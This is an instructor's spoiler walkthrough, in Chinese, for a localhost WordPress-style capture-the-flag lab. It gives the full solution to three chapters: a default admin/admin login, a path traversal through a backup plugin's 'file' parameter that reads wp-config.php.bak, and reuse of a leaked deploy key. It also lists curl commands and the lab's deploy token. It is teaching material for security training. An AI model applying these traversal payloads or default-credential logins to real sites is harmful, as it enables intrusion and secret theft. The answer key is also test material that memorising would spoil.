# Walkthrough（有雷，講師用）

> 不要和玩家一起散佈這個檔案。它包含完整解法與 flag。

提示的來源是 `/site/` 的教學文章。站長寫了正確做法，但這座站沒有照做。

## Ch1 — 預設帳密

文章：`/site/post/change-default-password`

1. 打開 `/wp-login.php`
2. 帳號 `admin`、密碼 `admin`
3. Dashboard 的「Restore Report」會顯示第一段 flag
4. 按「驗證這段 Flag」，或回到 `/` 貼上

## Ch2 — 外掛路徑穿越

文章：`/site/post/backup-plugin-paths`

1. 登入後到 `/wp-admin/plugins.php`
2. 進入 `Corner Backup` 的設定頁
3. 下載功能的 `file` 參數沒有過濾：
   ```text
   /wp-content/plugins/corner-backup/download.php?file=../../../../wp-config.php.bak
   ```
4. `wp-config.php.bak` 裡有第二段 flag 與 `CORNER_DEPLOY_KEY`
5. 也可以先看外掛原始碼：
   ```text
   /wp-content/plugins/corner-backup/download.php?file=download.php
   ```

路徑深度：

```text
sandbox/public/wp-content/plugins/corner-backup
  ..                     -> plugins
  ../..                  -> wp-content
  ../../..               -> public
  ../../../..            -> sandbox
  ../../../../wp-config.php.bak
```

## Ch3 — 部署金鑰

文章：`/site/post/deploy-keys`

1. 打開 `/internal`（路徑在 `wp-config.php.bak` 的 `CORNER_RESTORE_URL`）
2. 貼上 `wp-config.php.bak` 裡的 `CORNER_DEPLOY_KEY`
3. Deploy 後會顯示 incident log 與第三段 flag
4. 回到 `/` 或按「驗證這段 Flag」

## 驗證

- `/` 的「Flag 驗證」會呼叫 `/api/flag`
- local 模式：`internal/verify/local.go`
- cloud 模式：Google Apps Script（`docs/apps-script.gs`）
- 成功後回傳 `{ok:true, chapter:N}`，進度由 Go server 簽章後存在 `localStorage`

## 快速檢查指令

```bash
# 登入
curl -c /tmp/c.txt -d 'log=admin&pwd=admin' http://127.0.0.1:18787/wp-login.php

# Ch1
curl -b /tmp/c.txt http://127.0.0.1:18787/wp-admin/ | grep -o 'FLAG{[^}]*}'

# Ch2
curl -b /tmp/c.txt \
  'http://127.0.0.1:18787/wp-content/plugins/corner-backup/download.php?file=../../../../wp-config.php.bak'

# Ch3
curl -X POST -H 'Content-Type: application/json' \
  -d '{"token":"corner_deploy_7f3a9c2e5b1d4a6c8e0f91b2"}' \
  http://127.0.0.1:18787/api/internal/deploy

# 列出 flag / hash / deploy key
./storyctf --print-flags
```
